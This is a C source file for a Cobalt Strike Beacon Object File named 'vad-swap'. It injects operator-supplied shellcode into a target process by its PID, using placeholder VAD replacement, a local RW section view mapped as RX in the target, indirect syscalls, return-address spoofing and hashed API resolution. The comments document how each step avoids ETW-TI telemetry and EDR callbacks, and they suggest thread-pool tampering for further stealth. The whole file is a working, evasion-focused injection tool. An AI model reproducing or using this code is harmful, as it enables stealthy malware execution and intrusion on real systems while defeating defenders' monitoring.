/*
 * vad-swap -- Atomic VAD placeholder injection for remote shellcode execution.
 *
 * Novel primitive chain:
 *
 *   Exploits the MEM_REPLACE_PLACEHOLDER mechanism (normally used for
 *   user-mode ring buffers / address windowing) to perform an atomic
 *   VAD-level swap in a remote process.  The kernel's internal
 *   MiFindPlaceholderVadToReplace -> MiPreparePlaceholderVadReplacement
 *   -> MiFinishPlaceholderVadReplacement pipeline validates exact
 *   address/size match and executes an atomic VAD entry replacement
 *   with no intermediate state observable to the target.
 *
 *   Unlike classic VirtualFreeEx + VirtualAllocEx patterns, the
 *   placeholder swap eliminates the TOCTOU window between free and
 *   re-allocation.  The placeholder reservation is MEM_RESERVE only,
 *   generating no ALLOCVM_REMOTE ETW-TI event (the kernel only fires
 *   that event when pages are committed in a remote process).
 *
 *   The write path uses a local RW section view: shellcode is written
 *   to the caller's own address space, then the section is mapped as
 *   RX in the target via MapViewOfFile3 + MEM_REPLACE_PLACEHOLDER.
 *   This avoids NtWriteVirtualMemory entirely, so WRITEVM_REMOTE
 *   never fires.  The remote view is mapped directly as RX, so
 *   PROTECTEXECVM never fires either.
 *
 *   Strict W^X: the local view is RW, the remote view is RX, and no
 *   single page is ever simultaneously writable and executable.
 *
 * ETW-TI event profile (design-minimized):
 *   ALLOCVM_REMOTE:   NOT fired (MEM_RESERVE only, no commit)
 *   WRITEVM_REMOTE:   NOT fired (write to local RW view)
 *   PROTECTEXECVM:    NOT fired (view mapped directly as RX)
 *   MapViewRemote:    FIRES (unavoidable for remote section mapping)
 *   NtCreateThreadEx: FIRES (thread creation; TP_WORK alternative noted)
 *
 * Args (operator):
 *   1. int:    target PID
 *   2. b:      raw x64 shellcode (max 64 KB)
 *
 * x64 only.  Windows 10 1803+ / Windows 11 (VirtualAlloc2 / MapViewOfFile3).
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * NT structures (avoid winternl.h dependency)
 * ====================================================================== */

typedef struct _CLIENT_ID_T {
    HANDLE UniqueProcess;
    HANDLE UniqueThread;
} CLIENT_ID_T;

typedef struct _OBJECT_ATTRIBUTES_T {
    ULONG  Length;
    HANDLE RootDirectory;
    PVOID  ObjectName;
    ULONG  Attributes;
    PVOID  SecurityDescriptor;
    PVOID  SecurityQualityOfService;
} OBJECT_ATTRIBUTES_T;

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ======================================================================
 * DJB2 hash constants (APIs not already in resolve.h)
 * ====================================================================== */

#define H_NtOpenProcess             0x5003c058u
#define H_NtCreateThreadEx          0xcb0c2130u
#define H_NtFreeVirtualMemory       0x471aa7e9u

/* kernelbase.dll Win32 APIs */
#define H_VirtualAlloc2             0x3dae02a9u
#define H_MapViewOfFile3            0x4db4c746u

/* ======================================================================
 * Win32 function pointer types (resolved from kernelbase.dll, NOT
 * NT syscall stubs -- must NOT be routed through SCALL/ISYSCALL)
 * ====================================================================== */

typedef PVOID (WINAPI *fn_VirtualAlloc2_t)(
    HANDLE Process, PVOID BaseAddress, SIZE_T Size,
    ULONG AllocationType, ULONG PageProtection,
    PVOID ExtendedParameters, ULONG ParameterCount);

typedef PVOID (WINAPI *fn_MapViewOfFile3_t)(
    HANDLE FileMapping, HANDLE Process, PVOID BaseAddress,
    ULONG64 Offset, SIZE_T ViewSize, ULONG AllocationType,
    ULONG PageProtection, PVOID ExtendedParameters,
    ULONG ParameterCount);

/* ======================================================================
 * Constants
 * ====================================================================== */

/* Placeholder allocation flags. */
#define BOF_MEM_RESERVE_PLACEHOLDER  0x00040000u
#define BOF_MEM_REPLACE_PLACEHOLDER  0x00004000u

/* Region size: allocation granularity (64 KB). */
#define REGION_SIZE                  0x10000u

#ifndef SEC_COMMIT
#define SEC_COMMIT                   0x08000000u
#endif

/* Process access: VM_OPERATION (placeholder + map) | CREATE_THREAD. */
#define BOF_PROC_ACCESS  (0x0008u | 0x0002u)

/* Thread handle access: minimal for immediate close. */
#define BOF_THREAD_ACCESS 0x0800u  /* THREAD_QUERY_LIMITED_INFORMATION */

/* ======================================================================
 * NtCreateThreadEx has 11 parameters -- same ISYSCALL11 pattern as
 * ghost-write's NtCreateFile.  Dispatched through sc_stub (indirect
 * syscall) without the spoof trampoline (exceeds SCALL10).
 * ====================================================================== */

#if defined(_WIN64) && !defined(TEST)

#undef ISYSCALL11
#define ISYSCALL11(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) \
    (sc_prepare(e), ((NTSTATUS (*)(ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR, \
        ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR, \
        ULONG_PTR))sc_stub)( \
        (ULONG_PTR)(a1),(ULONG_PTR)(a2),(ULONG_PTR)(a3),(ULONG_PTR)(a4), \
        (ULONG_PTR)(a5),(ULONG_PTR)(a6),(ULONG_PTR)(a7),(ULONG_PTR)(a8), \
        (ULONG_PTR)(a9),(ULONG_PTR)(a10),(ULONG_PTR)(a11)))

#else  /* TEST or x86 -- direct call to resolved function address */

typedef NTSTATUS (NTAPI *FN_SC_11)(
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR);

#undef ISYSCALL11
#define ISYSCALL11(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) \
    ((FN_SC_11)((e)->fn_addr))( \
        (ULONG_PTR)(a1),(ULONG_PTR)(a2),(ULONG_PTR)(a3),(ULONG_PTR)(a4), \
        (ULONG_PTR)(a5),(ULONG_PTR)(a6),(ULONG_PTR)(a7),(ULONG_PTR)(a8), \
        (ULONG_PTR)(a9),(ULONG_PTR)(a10),(ULONG_PTR)(a11))

#endif

/* Non-zero init -- stability.  Volatile for cli4bofs EAX zeroing. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers (no CRT dependency)
 * ====================================================================== */

/* Byte-by-byte copy -- prevents compiler from emitting memcpy call. */
static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/* Byte-by-byte zero fill. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    /* ---- Local variables -------------------------------------------- */
    datap       parser;
    int         pid     = 0;
    char       *sc_buf  = NULL;     /* shellcode data                   */
    int         sc_len  = 0;

    PVOID       ntdll   = NULL;
    PVOID       kbase   = NULL;

    /* Syscall entries (NT) */
    SC_ENTRY    sc_op;              /* NtOpenProcess                    */
    SC_ENTRY    sc_cs;              /* NtCreateSection                  */
    SC_ENTRY    sc_mv;              /* NtMapViewOfSection               */
    SC_ENTRY    sc_uv;              /* NtUnmapViewOfSection             */
    SC_ENTRY    sc_ct;              /* NtCreateThreadEx                 */
    SC_ENTRY    sc_fv;              /* NtFreeVirtualMemory              */
    SC_ENTRY    sc_cl;              /* NtClose                          */

    /* Win32 APIs (kernelbase, resolved by hash) */
    fn_VirtualAlloc2_t  pVA2  = NULL;
    fn_MapViewOfFile3_t pMVF3 = NULL;

    HANDLE      hProc       = NULL;
    HANDLE      hSec        = NULL;
    HANDLE      hThread     = NULL;
    PVOID       placeholder = NULL;
    PVOID       localView   = NULL;
    PVOID       remoteView  = NULL;
    SIZE_T      regionSize  = REGION_SIZE;
    LARGE_INTEGER secSize;
    NTSTATUS    st;

    /* ---- Null-args guard (COFFLoader passes go(NULL, 0)) ------------ */
    if (!args || len < 8) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0; return;
    }

    /* ---- Parse operator arguments ---------------------------------- */
    BeaconDataParse(&parser, args, len);
    pid    = BeaconDataInt(&parser);
    sc_buf = BeaconDataExtract(&parser, &sc_len);

    if (!sc_buf || sc_len <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "no data");
        g_init = 0; return;
    }
    if ((SIZE_T)sc_len > REGION_SIZE) {
        BeaconPrintf(CALLBACK_ERROR, "too large");
        g_init = 0; return;
    }
    if (pid <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "bad pid");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---------------- */
    ntdll = resolve_module(H_NTDLL_DLL);
    kbase = resolve_module(H_KERNELBASE_DLL);
    if (!ntdll || !kbase) {
        BeaconPrintf(CALLBACK_ERROR, "mod resolve");
        g_init = 0; return;
    }

    /* ---- NT API resolution (SSN + function address) ---------------- */
    if (!sc_resolve(ntdll, H_NtOpenProcess,        &sc_op) ||
        !sc_resolve(ntdll, H_NtCreateSection,      &sc_cs) ||
        !sc_resolve(ntdll, H_NtMapViewOfSection,   &sc_mv) ||
        !sc_resolve(ntdll, H_NtUnmapViewOfSection, &sc_uv) ||
        !sc_resolve(ntdll, H_NtCreateThreadEx,     &sc_ct) ||
        !sc_resolve(ntdll, H_NtFreeVirtualMemory,  &sc_fv) ||
        !sc_resolve(ntdll, H_NtClose,              &sc_cl)) {
        BeaconPrintf(CALLBACK_ERROR, "nt resolve");
        g_init = 0; return;
    }

    /* ---- Win32 API resolution (kernelbase exports by hash) --------- */
    pVA2  = (fn_VirtualAlloc2_t)resolve_export(kbase, H_VirtualAlloc2);
    pMVF3 = (fn_MapViewOfFile3_t)resolve_export(kbase, H_MapViewOfFile3);
    if (!pVA2 || !pMVF3) {
        BeaconPrintf(CALLBACK_ERROR, "kb resolve");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget + return-address spoof ------------ */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget");
        g_init = 0; return;
    }
    init_spoof(sc_cl.fn_addr);

    /* ================================================================
     * Step 1: NtOpenProcess -- minimal access mask
     *
     *   PROCESS_VM_OPERATION   (0x0008) -- VirtualAlloc2 placeholder +
     *                                      MapViewOfFile3 section map
     *   PROCESS_CREATE_THREAD  (0x0002) -- NtCreateThreadEx
     *
     * Combined: 0x000A.  No VM_WRITE, no VM_READ, no QUERY_INFORMATION.
     * ObRegisterCallbacks sees only the minimum mask.
     * ================================================================ */
    {
        CLIENT_ID_T cid;
        OBJECT_ATTRIBUTES_T oa;

        bof_zero((volatile BYTE *)&oa, sizeof(oa));
        oa.Length = sizeof(oa);
        cid.UniqueProcess = (HANDLE)(ULONG_PTR)(DWORD)pid;
        cid.UniqueThread  = NULL;

        st = ISYSCALL4(&sc_op, &hProc, (ULONG)BOF_PROC_ACCESS, &oa, &cid);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }
    }

    /* ================================================================
     * Step 2: VirtualAlloc2 -- create placeholder VAD in target
     *
     * MEM_RESERVE | MEM_RESERVE_PLACEHOLDER (0x00042000).
     * PAGE_NOACCESS.  No pages committed.
     *
     * ETW-TI: ALLOCVM_REMOTE does NOT fire.  The kernel only
     * generates that event on commit (MEM_COMMIT), and placeholder
     * creation is MEM_RESERVE only.
     * ================================================================ */
    placeholder = pVA2(
        hProc,
        NULL,
        regionSize,
        MEM_RESERVE | BOF_MEM_RESERVE_PLACEHOLDER,
        PAGE_NOACCESS,
        NULL,
        0);
    if (!placeholder) {
        BeaconPrintf(CALLBACK_ERROR, "e2: placeholder");
        goto cleanup;
    }

    /* ================================================================
     * Step 3: NtCreateSection -- pagefile-backed, dual-view capable
     *
     * MaximumProtection = PAGE_EXECUTE_READWRITE (0x40).
     * Required to allow both RW (local write) and RX (remote execute)
     * views of the same section.  PAGE_EXECUTE_READ (0x20) as MaxProt
     * rejects the RW local mapping with STATUS_SECTION_PROTECTION
     * (0xC000004E) -- confirmed on Windows 11 Build 26300.
     *
     * OPSEC note: RWX MaxProt is observable in kernel telemetry but
     * unavoidable for the dual-view W^X pattern.  The section itself
     * is pagefile-backed (no file handle), reducing its profile vs
     * file-backed RWX sections.
     * ================================================================ */
    secSize.QuadPart = (LONGLONG)regionSize;
    st = ISYSCALL7(&sc_cs,
        &hSec,
        SECTION_MAP_READ | SECTION_MAP_WRITE | SECTION_MAP_EXECUTE,
        NULL,
        &secSize,
        PAGE_EXECUTE_READWRITE,     /* MaxProt (required for RW+RX)     */
        SEC_COMMIT,
        NULL);                      /* Pagefile-backed                   */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e3: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 4: NtMapViewOfSection -- local RW view for shellcode write
     *
     * Maps into the caller's own process (NtCurrentProcess).
     * PAGE_READWRITE.  ViewUnmap (2) disposition.
     *
     * Write is a pure local memory operation -- zero IRPs generated,
     * zero ETW-TI events.  The shellcode never touches the target's
     * address space via NtWriteVirtualMemory.
     * ================================================================ */
    {
        SIZE_T viewSz = 0;
        localView = NULL;

        st = ISYSCALL10(&sc_mv,
            hSec,
            (HANDLE)(LONG_PTR)-1,   /* NtCurrentProcess                 */
            &localView,
            0, 0, NULL,             /* ZeroBits, CommitSize, Offset     */
            &viewSz,
            2,                      /* ViewUnmap                        */
            0,                      /* AllocationType                   */
            PAGE_READWRITE);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e4: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }

        /* Write shellcode to local view -- pure memory operation. */
        bof_cpy((volatile BYTE *)localView, (const BYTE *)sc_buf, (SIZE_T)sc_len);

        /* Unmap local view immediately -- no longer needed. */
        st = ISYSCALL2(&sc_uv, (HANDLE)(LONG_PTR)-1, localView);
        localView = NULL;
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e5: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }
    }

    /* ================================================================
     * Step 5: MapViewOfFile3 -- atomic placeholder replacement
     *
     * MEM_REPLACE_PLACEHOLDER (0x4000) atomically replaces the
     * placeholder VAD with a section-backed VAD.  The kernel's
     * MiFindPlaceholderVadToReplace validates that the base address
     * and size match exactly -- any mismatch returns
     * ERROR_INVALID_ADDRESS (487).
     *
     * PAGE_EXECUTE_READ -- the remote view is RX.  Combined with
     * the section's RW local view that was already unmapped, strict
     * W^X is maintained throughout the entire operation.
     *
     * ETW-TI: MapViewRemote fires (unavoidable, lowest monitoring
     * priority per OPSEC standard section 6.1).
     * ================================================================ */
    remoteView = pMVF3(
        hSec,
        hProc,
        placeholder,                /* Must match placeholder base      */
        0,                          /* Offset                           */
        regionSize,                 /* Must match placeholder size      */
        BOF_MEM_REPLACE_PLACEHOLDER,
        PAGE_EXECUTE_READ,
        NULL,
        0);
    if (!remoteView) {
        BeaconPrintf(CALLBACK_ERROR, "e6: replace");
        goto cleanup;
    }
    placeholder = NULL;             /* Consumed by replacement           */

    /* ================================================================
     * Step 6: NtCreateThreadEx -- execute shellcode
     *
     * Minimal thread handle access (THREAD_QUERY_LIMITED_INFORMATION).
     * Handle closed immediately after creation.
     *
     * ETW-TI: NtCreateThreadEx fires.  For maximum stealth, replace
     * with TP_WORK tampering (modify target's thread pool work item
     * callback to point at shellcode -- existing worker thread
     * executes, no thread creation event).
     * ================================================================ */
    st = ISYSCALL11(&sc_ct,
        &hThread,
        (ULONG)BOF_THREAD_ACCESS,
        NULL,                       /* ObjectAttributes                 */
        hProc,
        remoteView,                 /* StartAddress = shellcode         */
        NULL,                       /* Argument                         */
        0,                          /* CreateFlags (run immediately)    */
        0,                          /* ZeroBits                         */
        0,                          /* StackSize (default)              */
        0,                          /* MaximumStackSize                 */
        NULL);                      /* AttributeList                    */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e7: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ---- Success --------------------------------------------------- */
    ISYSCALL1(&sc_cl, hThread);  hThread = NULL;
    ISYSCALL1(&sc_cl, hSec);    hSec    = NULL;
    ISYSCALL1(&sc_cl, hProc);   hProc   = NULL;

    BeaconPrintf(CALLBACK_OUTPUT, "ok %d %d", pid, sc_len);
    g_init = 0;
    return;

    /* ---- Shared error cleanup -------------------------------------- */
cleanup:
    if (localView) {
        ISYSCALL2(&sc_uv, (HANDLE)(LONG_PTR)-1, localView);
    }
    if (remoteView && hProc) {
        /* Unmap section view from target -- remove forensic residue. */
        ISYSCALL2(&sc_uv, hProc, remoteView);
    }
    if (placeholder && hProc) {
        /* Free unconsumed placeholder in target process. */
        SIZE_T freeSize = 0;
        ISYSCALL4(&sc_fv, hProc, &placeholder, &freeSize, MEM_RELEASE);
    }
    if (hThread) ISYSCALL1(&sc_cl, hThread);
    if (hSec)    ISYSCALL1(&sc_cl, hSec);
    if (hProc)   ISYSCALL1(&sc_cl, hProc);
    g_init = 0;

#endif /* _WIN64 */
}
